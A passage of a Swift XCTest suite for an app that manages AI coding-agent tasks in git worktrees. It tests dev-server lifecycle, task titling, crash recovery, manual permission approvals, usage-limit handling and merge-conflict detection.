        XCTAssertNil(model.task(id)?.port)

        await relaunch(with: savedTask(7, status: .completed))
        XCTAssertNil(model.task(7)?.port)
    }

    func testProjectWithoutServerCommandStillGetsAServer() async {
        useNoServerCommand()
        let id = await createCompletedTask()
        await model.restartServer(taskID: id)
        XCTAssertEqual(servers.starts, [.init(taskID: id, command: ProjectSetup.serverCommand(for: project), port: id)])
        XCTAssertEqual(servers.starts[0].command, ProjectSetup.staticServer)
        XCTAssertEqual(model.task(id)?.serverPID, servers.running[id])
    }

    func testServerSwitchesToTheDevScriptTheAgentCreated() async throws {
        useNoServerCommand()
        let (id, gate) = await createPausedTask()
        XCTAssertTrue(servers.starts.isEmpty)
        // Started (by the user, or the agent) while the agent works.
        await model.restartServer(taskID: id)
        XCTAssertEqual(servers.starts.map(\.command), [ProjectSetup.staticServer])

        // The agent scaffolds a Next.js app in the empty folder, without installing it.
        let worktree = model.task(id)!.worktreeURL
        try Data(#"{"scripts":{"dev":"next dev"}}"#.utf8).write(to: worktree.appendingPathComponent("package.json"))
        gate.open()
        await waitForStatus(id, .completed)
        await model.flush()
        XCTAssertEqual(servers.starts.map(\.command), [ProjectSetup.staticServer, "npm install && npm run dev"])

        // Installed now: a restart runs the script alone.
        try FileManager.default.createDirectory(at: worktree.appendingPathComponent("node_modules"),
                                                withIntermediateDirectories: true)
        await model.restartServer(taskID: id)
        XCTAssertEqual(servers.starts.last?.command, "npm run dev")
    }

    func testRestartMovesOffAPortSomethingElseTookMeanwhile() async {
        let id = await createCompletedTask()
        XCTAssertEqual(model.task(id)?.port, id)
        ports.taken = [id]  // another project's server grabbed it while ours was down
        await model.restartServer(taskID: id)
        XCTAssertEqual(model.task(id)?.port, id + 1)
        XCTAssertEqual(servers.starts.last?.port, id + 1)
    }

    func testTaskFromBeforeEveryTaskHadAServerGetsOneOnLaunchAndRestart() async {
        project.serverCommand = ""
        git.existingBranches = ["shift/2001", "shift/2002"]
        var old = savedTask(2001, status: .completed)
        old.port = nil
        let other = savedTask(2002, status: .completed)
        ports.taken = [2001]
        store.state = AppState(projects: [project], tasks: [other, old], nextTaskID: 2003)
        model = makeModel()
        await model.start()
        // On launch already, so the task shows its server button.
        XCTAssertEqual(model.task(2001)?.port, 2003, "2001 is in use and 2002 belongs to the other task")
        await model.restartServer(taskID: 2002)
        await model.restartServer(taskID: 2001)
        await model.flush()

        let command = ProjectSetup.serverCommand(for: project)
        XCTAssertEqual(model.task(2001)?.port, 2003, "2001 is in use and 2002 belongs to the other task")
        XCTAssertEqual(servers.starts, [.init(taskID: 2002, command: command, port: 2002),
                                        .init(taskID: 2001, command: command, port: 2003)])
        XCTAssertEqual(store.state.tasks, model.tasks)

        await model.restartServer(taskID: 2001)
        XCTAssertEqual(servers.starts.last, .init(taskID: 2001, command: command, port: 2003))
        XCTAssertEqual(servers.starts.count, 3)
    }

    // MARK: Servers only while wanted

    func testServerStartsWhenAskedAndStopsOnceIdleForItsTTL() async {
        git.existingBranches = ["shift/2001"]
        await relaunch(with: savedTask(2001, status: .completed))
        XCTAssertTrue(servers.starts.isEmpty, "Not started at launch")

        await model.restartServer(taskID: 2001)
        XCTAssertEqual(servers.starts.count, 1)

        await model.stopUnusedServers()
        XCTAssertNotNil(servers.running[2001], "Just used")

        model.serverTTL = 0
        model.serverIdleSlack = 24 * 3600
        await model.stopUnusedServers()
        XCTAssertNotNil(servers.running[2001], "TTL off: never stopped")
        model.serverTTL = 5

        ports.visited = [2001]
        await model.stopUnusedServers()
        XCTAssertNotNil(servers.running[2001], "A browser tab has it open")

        ports.visited = []
        await model.stopUnusedServers()
        XCTAssertNil(servers.running[2001])
        XCTAssertNil(model.task(2001)?.serverPID)

        await model.restartServer(taskID: 2001)
        XCTAssertEqual(servers.starts.count, 2, "Started again")
    }

    func testServersOffStopsAndKeepsThemOff() async {
        git.existingBranches = ["shift/2001"]
        await relaunch(with: savedTask(2001, status: .completed))
        await model.restartServer(taskID: 2001)
        XCTAssertNotNil(servers.running[2001])

        var off = model.project(project.id)!
        off.serversOff = true
        model.updateProject(off)
        await waitFor("its server to stop") { self.servers.running[2001] == nil }
        XCTAssertNil(model.task(2001)?.serverPID)

        await model.restartServer(taskID: 2001)
        XCTAssertNil(servers.running[2001])
        let base = await model.baseServerURL(projectID: project.id)
        XCTAssertNil(base)
        XCTAssertEqual(servers.starts.count, 1)

        off.serversOff = false
        model.updateProject(off)
        await model.restartServer(taskID: 2001)
        XCTAssertNotNil(servers.running[2001])
    }

    // MARK: Title and description

    func testAgentTitleAndDescriptionReplaceTheLocalTitle() async {
        let gate = Gate()
        agent.scripts.append([.emit(.sessionStarted(id: "s1")), .pause(gate),
                              .emit(.described(title: "Marketing homepage", description: "The homepage sells the brand first.")),
                              .emit(.finished(.completed(summary: "Done")))])
        let id = model.createTask(projectID: project.id, prompt: "the homepage as is is focused on ordering")!
        await waitFor("the agent to pause") { gate.waiting == 1 }
        XCTAssertEqual(model.task(id)?.title, "the homepage as is is focused on ordering")
        XCTAssertNil(model.task(id)?.description)

        gate.open()
        await waitForStatus(id, .completed)
        await model.flush()
        XCTAssertEqual(model.task(id)?.title, "Marketing homepage")
        XCTAssertEqual(model.task(id)?.description, "The homepage sells the brand first.")
        XCTAssertEqual(notifier.notifications.last?.body, "Marketing homepage is ready for review.")
        XCTAssertEqual(store.state.tasks, model.tasks)
    }

    func testAutoTagsAsksOnceAndKeepsTheProjectsSpelling() async {
        var tagged = project!
        tagged.autoTags = true
        tagged.tagColors = ["Checkout": .blue]
        model.updateProject(tagged)
        agent.scripts.append([.emit(.tagged(["checkout", "auth"])), .emit(.finished(.completed(summary: "Done")))])
        let id = model.createTask(projectID: project.id, prompt: "Fix the pay button")!
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests[0].tags, ["Checkout"])
        XCTAssertEqual(model.task(id)?.tags, ["Checkout", "auth"])
        XCTAssertEqual(model.project(project.id)?.color(ofTag: "Checkout"), .blue)

        agent.scripts.append([.emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 }
        XCTAssertNil(agent.requests[1].tags)
    }

    func testPartialOrMissingDescriptionKeepsWhatIsThere() async {
        let id = await createCompletedTask()
        XCTAssertEqual(model.task(id)?.title, "Do the thing")

        agent.scripts.append([.emit(.described(title: nil, description: "Why it matters.")),
                              .emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 && self.status(id) == .completed }
        XCTAssertEqual(model.task(id)?.title, "Do the thing")
        XCTAssertEqual(model.task(id)?.description, "Why it matters.")

        agent.scripts.append([.emit(.described(title: "New goal", description: nil)),
                              .emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "Change of plan")
        await waitFor("the third run") { self.agent.requests.count == 3 && self.status(id) == .completed }
        XCTAssertEqual(model.task(id)?.title, "New goal", "still the local title until now")
        XCTAssertEqual(model.task(id)?.description, "Why it matters.")
    }

    func testTheAgentNamesATaskOnlyOnce() async {
        let id = await createCompletedTask()
        agent.scripts.append([.emit(.described(title: "First name", description: "What it does.")),
                              .emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 && self.status(id) == .completed }
        XCTAssertEqual(model.task(id)?.title, "First name")

        agent.scripts.append([.emit(.described(title: "Second name", description: "What it does now.")),
                              .emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "Even more")
        await waitFor("the third run") { self.agent.requests.count == 3 && self.status(id) == .completed }
        XCTAssertEqual(agent.requests[2].description, "What it does.")
        XCTAssertEqual(model.task(id)?.title, "First name")
        XCTAssertEqual(model.task(id)?.description, "What it does now.")
    }

    func testARenameIsNotOverwrittenByTheAgent() async {
        let gate = Gate()
        agent.scripts.append([.emit(.sessionStarted(id: "s1")), .pause(gate),
                              .emit(.described(title: "Agent name", description: "What it does.")),
                              .emit(.finished(.completed(summary: "Done")))])
        let id = model.createTask(projectID: project.id, prompt: "Do the thing")!
        await waitFor("the agent to pause") { gate.waiting == 1 }
        model.rename(taskID: id, to: "  ")
        XCTAssertEqual(model.task(id)?.title, "Do the thing")
        model.rename(taskID: id, to: " My name ")
        gate.open()
        await waitForStatus(id, .completed)
        XCTAssertEqual(model.task(id)?.title, "My name")
        XCTAssertEqual(model.task(id)?.description, "What it does.")
    }

    func testStartingAgainDoesNotInterruptRunningTasks() async {
        // The window calls start() every time it is reopened.
        let gate = Gate()
        agent.scripts.append([.emit(.sessionStarted(id: "s1")), .pause(gate), .emit(.finished(.completed(summary: "Done")))])
        let id = model.createTask(projectID: project.id, prompt: "Do the thing")!
        await waitFor("the agent to pause") { gate.waiting == 1 }
        let startsBefore = servers.starts.count

        await model.start()
        XCTAssertEqual(status(id), .working)
        XCTAssertEqual(servers.starts.count, startsBefore)

        gate.open()
        await waitForStatus(id, .completed)
    }

    func testTaskWithoutDescriptionAsksForOneOnItsNextTurn() async {
        // Tasks created before agents wrote titles have a session but no description.
        let id = await createCompletedTask()
        XCTAssertNil(model.task(id)?.description)

        agent.scripts.append([.emit(.described(title: "Real title", description: "What it does.")),
                              .emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "More")
        await waitFor("the second run") { self.agent.requests.count == 2 && self.status(id) == .completed }
        XCTAssertTrue(agent.requests[1].needsDescription)

        agent.scripts.append([.emit(.finished(.completed(summary: "Done")))])
        model.sendPrompt(taskID: id, text: "Even more")
        await waitFor("the third run") { self.agent.requests.count == 3 && self.status(id) == .completed }
        XCTAssertFalse(agent.requests[2].needsDescription)
    }

    func testResolvingAConflictDoesNotRenameTheTask() async {
        git.canMerge = false
        let id = model.createTask(projectID: project.id, prompt: "Do the thing")!
        await waitForStatus(id, .conflict)
        git.canMerge = true
        agent.scripts.append([.emit(.described(title: "Resolve merge conflicts", description: "Merging main.")),
                              .emit(.finished(.completed(summary: "Resolved")))])
        model.resolveConflict(taskID: id)
        await waitForStatus(id, .completed)
        XCTAssertEqual(model.task(id)?.title, "Do the thing")
        XCTAssertNil(model.task(id)?.description)
    }

    func testMissingWorktreeIsRecreatedOnRestartServer() async {
        useSetupCommand()
        git.existingBranches = ["shift/2001"]
        await relaunch(with: savedTask(2001, status: .completed, worktreeExists: false, serverPID: 77))

        XCTAssertEqual(status(2001), .completed)
        XCTAssertEqual(servers.stoppedOrphans, [77])
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertNil(model.task(2001)?.serverPID)

        await model.restartServer(taskID: 2001)
        XCTAssertTrue(FileManager.default.fileExists(atPath: temp.path + "/gone"))
        XCTAssertEqual(git.calls, ["add shift/2001", "exclude gone"])
        XCTAssertEqual(servers.runs.map(\.command), ["pnpm install"])
        XCTAssertEqual(servers.starts, [.init(taskID: 2001, command: "pnpm dev", port: 2001)])
        XCTAssertEqual(status(2001), .completed)
        XCTAssertTrue(agent.requests.isEmpty)
    }

    func testMissingWorktreeIsRecreatedBeforeTheAgentRuns() async {
        useSetupCommand()
        git.existingBranches = ["shift/2001"]
        await relaunch(with: savedTask(2001, status: .working, worktreeExists: false))
        XCTAssertTrue(model.task(2001)!.canResume)

        model.resume(taskID: 2001)
        await waitForStatus(2001, .completed)
        XCTAssertEqual(Array(git.calls.prefix(2)), ["add shift/2001", "exclude gone"])
        XCTAssertEqual(servers.runs.count, 1)
        XCTAssertTrue(servers.starts.isEmpty)
        XCTAssertEqual(agent.requests.first?.sessionID, "s9", "the branch still has the work: same session")
        XCTAssertEqual(agent.requests.first?.worktree.path, temp.path + "/gone")
    }

    func testMissingBranchStartsOverFromBase() async {
        var saved = savedTask(2001, status: .working, worktreeExists: false)
        saved.prompts = [Prompt(text: "Do the thing")]
        await relaunch(with: saved)
        XCTAssertEqual(status(2001), .blocked)
        XCTAssertEqual(model.task(2001)?.blockedReason,
                       "The branch shift/2001 is missing. Send a prompt to start the task again from main.")

        model.sendPrompt(taskID: 2001, text: "Again")
        await waitForStatus(2001, .completed)
        XCTAssertEqual(git.calls.first, "create shift/2001 from main")
        XCTAssertNil(agent.requests.first?.sessionID)
        XCTAssertEqual(agent.requests.first?.prompt, "Do the thing\n\nAgain")
    }

    func testRecoveryExternallyMergedIsCleanedUp() async {
        git.existingBranches = ["shift/2001"]
        git.merged = true
        await relaunch(with: savedTask(2001, status: .completed, serverPID: 77))

        let task = model.task(2001)!
        XCTAssertEqual(task.status, .merged)
        XCTAssertNotNil(task.mergedAt)
        XCTAssertNil(task.port)
        XCTAssertNil(task.serverPID)
        XCTAssertEqual(git.calls, ["remove shift/2001"])
        XCTAssertEqual(servers.stoppedOrphans, [77])
        XCTAssertTrue(servers.running.isEmpty)
    }

    func testRecoveryDoesNotTreatUnfinishedOrDirtyWorkAsMerged() async {
        git.existingBranches = ["shift/2001"]
        git.merged = true
        // A branch without commits yet is "merged" as far as git can tell.
        await relaunch(with: savedTask(2001, status: .needsInput))
        XCTAssertEqual(status(2001), .needsInput)

        git.pendingChanges = DiffSummary(files: [FileChange(path: "a.txt", kind: .modified)])
        await relaunch(with: savedTask(2001, status: .completed))
        XCTAssertEqual(status(2001), .completed)
        XCTAssertEqual(git.calls, [])
    }

    func testRecoveryLeavesMergedTasksAlone() async {
        await relaunch(with: savedTask(2001, status: .merged, worktreeExists: false))
        XCTAssertEqual(status(2001), .merged)
        XCTAssertTrue(servers.starts.isEmpty)
    }

    func testStartDetectsAgents() {
        XCTAssertEqual(model.installedAgents, [.claudeCode: AgentInstallation(path: "/usr/local/bin/agent")])
    }

    // MARK: Manual permissions

    /// A manual-permissions task whose agent waits for an answer to "Run `pnpm install`".
    func createTaskAwaitingApproval(then rest: [MockAgent.Step] = [.emit(.finished(.completed(summary: "Installed")))])
        async -> Int {
        project.permissions = .manual
        model.updateProject(project)
        agent.scripts.append([.emit(.sessionStarted(id: "s1")), .emit(.activity("Installing…")),
                              .ask(id: "a1", summary: "Run `pnpm install`")] + rest)
        let id = model.createTask(projectID: project.id, prompt: "Add date-fns")!
        await waitForStatus(id, .needsInput)
        return id
    }

    func testApprovalAllowedContinuesTheSameRun() async {
        let id = await createTaskAwaitingApproval()
        let task = model.task(id)!
        XCTAssertEqual(task.approvalRequest, "Run `pnpm install`")
        XCTAssertNil(task.question)
        XCTAssertNil(task.activity)
        XCTAssertEqual(agent.requests.first?.permissions, .manual)
        await model.flush()
        XCTAssertEqual(notifier.notifications.map(\.body), ["Add date-fns needs your attention."])
        XCTAssertEqual(notifier.notifications.map(\.taskID), [id])
        XCTAssertEqual(notifier.badges.last, 1)
        XCTAssertEqual(store.state.tasks.first?.approvalRequest, "Run `pnpm install`")

        model.answerApproval(taskID: id, allow: true)
        XCTAssertEqual(status(id), .working)
        XCTAssertNil(model.task(id)?.approvalRequest)

        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.answers, [.init(id: "a1", allow: true)])
        XCTAssertEqual(agent.requests.count, 1)
        XCTAssertEqual(model.task(id)?.summary, "Installed")
        XCTAssertNil(model.task(id)?.approvalRequest)
    }

    func testApprovalDeniedAgentCarriesOn() async {
        let id = await createTaskAwaitingApproval(then: [.emit(.finished(.completed(summary: "Skipped the install")))])
        model.answerApproval(taskID: id, allow: false)
        XCTAssertEqual(status(id), .working)
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.answers, [.init(id: "a1", allow: false)])
        XCTAssertEqual(agent.requests.count, 1)
        // Answering again, or with nothing pending, does nothing.
        model.answerApproval(taskID: id, allow: true)
        XCTAssertEqual(agent.answers.count, 1)
    }

    func testApprovalsAreShownOneAtATime() async {
        let id = await createTaskAwaitingApproval(then: [.ask(id: "a2", summary: "Edit `src/app.css`"),
                                                          .emit(.finished(.completed(summary: "Done")))])
        model.answerApproval(taskID: id, allow: true)
        await waitFor("the second request") { self.model.task(id)?.approvalRequest == "Edit `src/app.css`" }
        XCTAssertEqual(status(id), .needsInput)
        model.answerApproval(taskID: id, allow: false)
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.answers, [.init(id: "a1", allow: true), .init(id: "a2", allow: false)])
        await model.flush()
        XCTAssertEqual(notifier.notifications.map(\.body), ["Add date-fns needs your attention.", "Add date-fns needs your attention.", "Add date-fns is ready for review."])
    }

    func testPromptInsteadOfAnAnswerDeniesWithIt() async {
        let id = await createTaskAwaitingApproval()
        model.sendPrompt(taskID: id, text: "Use npm instead")
        XCTAssertEqual(status(id), .working)
        XCTAssertNil(model.task(id)?.approvalRequest)
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.answers, [.init(id: "a1", allow: false, message: "Use npm instead")])
        XCTAssertEqual(agent.requests.count, 1, "the agent took the prompt with the denial")
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Add date-fns", "Use npm instead"])
    }

    func testPromptInsteadOfAnAnswerIsQueuedIfTheAgentTakesNoMessage() async {
        agent = MockAgent(takesMessages: false)
        model = makeModel()
        await model.start()
        let id = await createTaskAwaitingApproval()
        model.sendPrompt(taskID: id, text: "Use npm instead")
        XCTAssertEqual(status(id), .working)
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.answers, [.init(id: "a1", allow: false, message: "Use npm instead")])
        XCTAssertEqual(agent.requests.map(\.prompt), ["Add date-fns", "Use npm instead"])
        XCTAssertEqual(agent.requests.last?.sessionID, "s1")
    }

    func testStopWhileApprovalIsPending() async {
        let id = await createTaskAwaitingApproval()
        model.stop(taskID: id)
        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(model.task(id)?.blockedReason, "Stopped")
        XCTAssertNil(model.task(id)?.approvalRequest)
        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }
        model.answerApproval(taskID: id, allow: true)
        XCTAssertTrue(agent.answers.isEmpty)
        XCTAssertEqual(status(id), .blocked)
        await model.flush()
        XCTAssertNil(store.state.tasks.first?.approvalRequest)

        model.sendPrompt(taskID: id, text: "Carry on")
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.last?.prompt, "Carry on")
    }

    func testMergeWhileApprovalIsPending() async {
        let id = await createTaskAwaitingApproval()
        await model.merge(taskID: id)
        XCTAssertEqual(status(id), .merged)
        XCTAssertNil(model.task(id)?.approvalRequest)
        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }
    }

    func testDeleteWhileApprovalIsPending() async {
        let id = await createTaskAwaitingApproval()
        await model.delete(taskID: id)
        XCTAssertNil(model.task(id))
        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }
        XCTAssertTrue(git.existingBranches.isEmpty)
    }

    func testShutdownWhileApprovalIsPending() async {
        let id = await createTaskAwaitingApproval()
        await model.shutdown()
        XCTAssertEqual(status(id), .blocked)
        XCTAssertEqual(store.state.tasks.first?.blockedReason, AppModel.interruptedReason)
        XCTAssertNil(store.state.tasks.first?.approvalRequest)
    }

    func testRestartWithAPendingApprovalBecomesInterrupted() async {
        git.existingBranches = ["shift/2001"]
        var saved = savedTask(2001, status: .needsInput)
        saved.approvalRequest = "Run `pnpm install`"
        await relaunch(with: saved)
        let task = model.task(2001)!
        XCTAssertEqual(task.status, .blocked)
        XCTAssertEqual(task.blockedReason, AppModel.interruptedReason)
        XCTAssertNil(task.approvalRequest)
        XCTAssertEqual(task.sessionID, "s9")
        XCTAssertEqual(store.state.tasks, model.tasks)
    }

    // MARK: Shutdown

    func testShutdownStopsEverythingAndFlushes() async {
        let (id, gate) = await createPausedTask()
        await model.shutdown()
        gate.open()

        await waitFor("the agent to be terminated") { self.agent.terminated == 1 }
        XCTAssertTrue(servers.stoppedAll)
        XCTAssertEqual(store.state.tasks.first?.status, .blocked)
        XCTAssertEqual(store.state.tasks.first?.blockedReason, AppModel.interruptedReason)
        XCTAssertNil(store.state.tasks.first?.serverPID)
        XCTAssertEqual(store.state.tasks, model.tasks)
        XCTAssertEqual(status(id), .blocked)
    }

    // MARK: Projects

    func testAddProjectRejectsNonRepository() async {
        git.isRepo = false
        let added = await model.addProject(at: temp.appendingPathComponent("notes"))
        XCTAssertNil(added)
        XCTAssertEqual(model.lastError, "notes is not a Git repository.")
        XCTAssertEqual(model.projects.count, 1)
    }

    func testAddProjectInitializesGitWhenAsked() async {
        git.isRepo = false
        let added = await model.addProject(at: temp.appendingPathComponent("notes"), initializingGit: true)
        XCTAssertEqual(added?.name, "notes")
        XCTAssertEqual(git.calls, ["init notes"])
        XCTAssertNil(model.lastError)
    }

    func testAddProjectDefaults() async {
        git.branchList = ["develop", "master"]
        let added = await model.addProject(at: temp.appendingPathComponent("site"))
        await model.flush()
        XCTAssertEqual(added?.name, "site")
        XCTAssertEqual(added?.baseBranch, "master")
        XCTAssertEqual(added?.defaultAgent, .claudeCode)
        XCTAssertEqual(store.state.projects.count, 2)

        git.branchList = ["develop"]
        git.current = "develop"
        let other = await model.addProject(at: temp.appendingPathComponent("other"))
        XCTAssertEqual(other?.baseBranch, "develop")
    }

    func testMoveProjectsPersistsOrder() async {
        await model.addProject(at: temp.appendingPathComponent("b"))
        await model.addProject(at: temp.appendingPathComponent("c"))
        let names = { self.model.projects.map(\.name) }
        let first = names()[0]
        model.moveProjects(from: [2], to: 0)
        XCTAssertEqual(names(), ["c", first, "b"])
        model.moveProjects(from: [0], to: 3)
        XCTAssertEqual(names(), [first, "b", "c"])
        await model.flush()
        XCTAssertEqual(store.state.projects.map(\.name), [first, "b", "c"])
    }

    func testRemoveProjectDeletesItsTasks() async {
        let id = await createCompletedTask()
        await model.removeProject(project.id)
        await model.flush()
        XCTAssertNil(model.task(id))
        XCTAssertTrue(model.projects.isEmpty)
        XCTAssertTrue(servers.running.isEmpty)
        XCTAssertTrue(git.existingBranches.isEmpty)
        XCTAssertEqual(store.state, AppState(projects: [], tasks: [], nextTaskID: 3002))
    }

    func testRestartServer() async {
        let id = await createCompletedTask()
        XCTAssertTrue(servers.starts.isEmpty)
        await model.restartServer(taskID: id)
        XCTAssertEqual(servers.starts.count, 1)
        XCTAssertEqual(model.task(id)?.serverPID, servers.running[id])

        servers.startError = MockError("port in use")
        await model.restartServer(taskID: id)
        XCTAssertEqual(model.lastError, "Dev server failed to start: port in use")
        XCTAssertNil(model.task(id)?.serverPID)
    }

    // MARK: Resume

    func testStoppedTaskResumesWithoutANewPrompt() async {
        let (id, _) = await createPausedTask()
        XCTAssertFalse(model.task(id)!.canResume)
        model.stop(taskID: id)
        XCTAssertTrue(model.task(id)!.canResume)

        model.resume(taskID: id)
        XCTAssertEqual(status(id), .working)
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.last?.prompt, "Continue the task.")
        XCTAssertEqual(agent.requests.last?.sessionID, "s1")
        XCTAssertEqual(model.task(id)?.prompts.map(\.text), ["Do the thing"])
        XCTAssertFalse(model.task(id)!.canResume)
        model.resume(taskID: id)
        XCTAssertEqual(status(id), .completed, "only stopped or interrupted tasks resume")
    }

    func testUsageLimitedTaskContinuesOnceTheLimitResets() async {
        agent.currentUsage = AgentUsage(windows: [.init(name: "5-hour", usedPercent: 100, resetsAt: .now + 3600)])
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.finished(.blocked(reason: "You've hit your usage limit.")))],
                         [.emit(.finished(.completed(summary: "Done")))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertTrue(model.task(id)!.isUsageLimited)
        await waitFor("the reset time") { self.model.limitResetsAt(taskID: id) != nil }

        await model.continueLimitedTasks()
        XCTAssertEqual(status(id), .blocked, "not before the reset")
        model.sendPrompt(taskID: id, text: "Also this")
        XCTAssertEqual(status(id), .blocked, "queued until the reset")
        XCTAssertEqual(model.task(id)?.prompts.last?.isPending, true)

        agent.currentUsage = AgentUsage(windows: [.init(name: "5-hour", usedPercent: 0, resetsAt: .now + 18000)])
        await model.refreshUsage(.claudeCode)
        XCTAssertNotNil(model.limitResetsAt(taskID: id), "the last reset read is kept")
        // The reading from before the reset still says used up, with a reset time now past.
        agent.currentUsage = AgentUsage(windows: [.init(name: "5-hour", usedPercent: 100, resetsAt: .now - 1)])
        await model.refreshUsage(.claudeCode)
        agent.currentUsage = AgentUsage(windows: [.init(name: "5-hour", usedPercent: 0, resetsAt: .now + 18000)])
        model.setRestartsAfterLimit(taskID: id, false)
        await model.continueLimitedTasks()
        XCTAssertEqual(status(id), .blocked, "turned off: waits for Continue")
        model.setRestartsAfterLimit(taskID: id, true)
        await model.continueLimitedTasks()
        await waitForStatus(id, .completed)
        XCTAssertEqual(agent.requests.last?.prompt, "Also this", "the queued prompt instead of Continue")
        XCTAssertEqual(model.task(id)?.prompts.last?.isPending, false)
    }

    func testSwitchingAgentContinuesAUsageLimitedTask() async {
        let codex = MockAgent(kind: .codex)
        codex.scripts = [[.emit(.finished(.completed(summary: "Done")))]]
        model = AppModel(services: Services(git: git, agents: [.claudeCode: agent, .codex: codex], servers: servers, ports: ports,
                                            notifier: notifier, store: store),
                         worktrees: temp.appendingPathComponent("worktrees"))
        await model.start()
        agent.scripts = [[.emit(.sessionStarted(id: "s1")), .emit(.finished(.blocked(reason: "You've hit your usage limit.")))]]
        let id = model.createTask(projectID: project.id, prompt: "Do it")!
        await waitForStatus(id, .blocked)
        XCTAssertTrue(model.task(id)!.isUsageLimited)

        model.setAgent(taskID: id, to: .codex, model: "o3")
        await waitForStatus(id, .completed)
        XCTAssertEqual(model.task(id)?.agent, .codex)
        XCTAssertEqual(codex.requests.count, 1)
        XCTAssertEqual(codex.requests[0].model, "o3", "continues on the model picked with the agent")
        XCTAssertNil(codex.requests[0].sessionID, "a new session on the other agent")
    }

    func testUsageLimitMessage() {
        XCTAssertTrue(TaskItem.isUsageLimit("You've hit your 5-hour limit · resets 2:30pm (Europe/Lisbon)"))
        XCTAssertTrue(TaskItem.isUsageLimit("You've hit your usage limit."))
        XCTAssertFalse(TaskItem.isUsageLimit("Tests failed."))
        let lisbon = TimeZone(identifier: "Europe/Lisbon")!
        var calendar = Calendar(identifier: .gregorian)
        calendar.timeZone = lisbon
        let morning = calendar.date(from: DateComponents(year: 2026, month: 12, day: 4, hour: 9))!
        let reset = TaskItem.limitReset(in: "You've hit your 5-hour limit · resets 2:30pm (Europe/Lisbon)", after: morning)
        XCTAssertEqual(reset, calendar.date(from: DateComponents(year: 2026, month: 12, day: 4, hour: 14, minute: 30)))
        XCTAssertNil(TaskItem.limitReset(in: "You've hit your usage limit.", after: morning))
    }

    // MARK: Mergeability

    func testRefreshFlipsBetweenCompletedAndConflictAndNotifiesOnce() async {
        let id = await createCompletedTask()
        git.canMerge = false
        await model.refreshMergeability()
        XCTAssertEqual(status(id), .conflict)
        await model.refreshMergeability()
        await model.flush()
        XCTAssertEqual(notifier.notifications.map(\.body), ["Do the thing is ready for review.", "Do the thing needs your attention."])
        XCTAssertEqual(git.calls.filter { $0.hasPrefix("commit") }.count, 3, "leftovers are committed first")

        git.canMerge = true
        await model.refreshMergeability()
        XCTAssertEqual(status(id), .completed)
        await model.flush()
        XCTAssertEqual(notifier.notifications.count, 2)
    }

    func testRefreshLeavesWorkingTasksAlone() async {
        let (id, gate) = await createPausedTask()
        git.canMerge = false
        await model.refreshMergeability()
        XCTAssertEqual(status(id), .working)
        XCTAssertFalse(git.calls.contains("commit 3001"))
        gate.open()
        await waitForStatus(id, .conflict)
    }

    func testMergeRechecksTheOtherTasks() async {
        let first = await createCompletedTask()
        let second = await createCompletedTask()
        git.canMerge = false
        await model.merge(taskID: first)
        XCTAssertEqual(status(first), .merged)
        XCTAssertEqual(status(second), .conflict)
    }

    // MARK: Diff errors

    func testDiffErrorsAreReported() async {
        let id = await createCompletedTask()
        git.diffError = GitError(message: "fatal: bad object HEAD\nmore")
        guard case .failure(let error) = await model.loadDiff(taskID: id) else { return XCTFail("expected an error") }
        XCTAssertEqual(error.localizedDescription, "bad object HEAD")
        guard case .failure = await model.loadChanges(taskID: id) else { return XCTFail("expected an error") }
        let diff = await model.diff(taskID: id)
        XCTAssertEqual(diff, [])
        let changes = await model.changes(taskID: id)
        XCTAssertNil(changes)

        git.diffError = nil
        git.pendingChanges = DiffSummary(files: [FileChange(path: "a.txt", kind: .modified)])
        let loaded = await model.loadDiff(taskID: id)
        XCTAssertEqual(try loaded.get().map(\.id), ["a.txt"])
    }

    func testMergeErrorShowsItsFirstLine() async {
        let id = await createCompletedTask()
        git.mergeError = GitError(message: "fatal: refusing to merge\nhint: something")
        await model.merge(taskID: id)
        XCTAssertEqual(model.lastError, "Could not merge Do the thing: refusing to merge")
    }

    // MARK: Misc

    func testPreviewModelActionsAreNoOps() async {
        let preview = AppModel.preview()
        let before = preview.tasks
        XCTAssertNil(preview.createTask(projectID: preview.projects[0].id, prompt: "Hi"))
        preview.sendPrompt(taskID: 3001, text: "Hi")
        preview.stop(taskID: 3003)
        preview.resolveConflict(taskID: 3002)
        await preview.merge(taskID: 3001)
        await preview.delete(taskID: 3001)
        await preview.start()
        await preview.shutdown()
        preview.resume(taskID: 3005)
        await preview.refreshMergeability()
        XCTAssertEqual(preview.tasks, before)
        let running = await preview.isServerRunning(taskID: 3001)
        XCTAssertTrue(running)
        let merged = await preview.isServerRunning(taskID: 2998)
        XCTAssertFalse(merged)
        let blocked = await preview.isServerRunning(taskID: 3005)
        XCTAssertFalse(blocked, "blocked preview tasks show a stopped server")
        // Finished preview tasks have a sample diff; others none.
        let diff = await preview.loadDiff(taskID: 3001)
        XCTAssertEqual(try diff.get().count, 4)
        let changes = await preview.loadChanges(taskID: 3001)
        XCTAssertEqual(try changes.get().files.count, 4)
        let working = await preview.loadDiff(taskID: 3003)
        XCTAssertEqual(try working.get(), [])
    }

    func testTitles() {
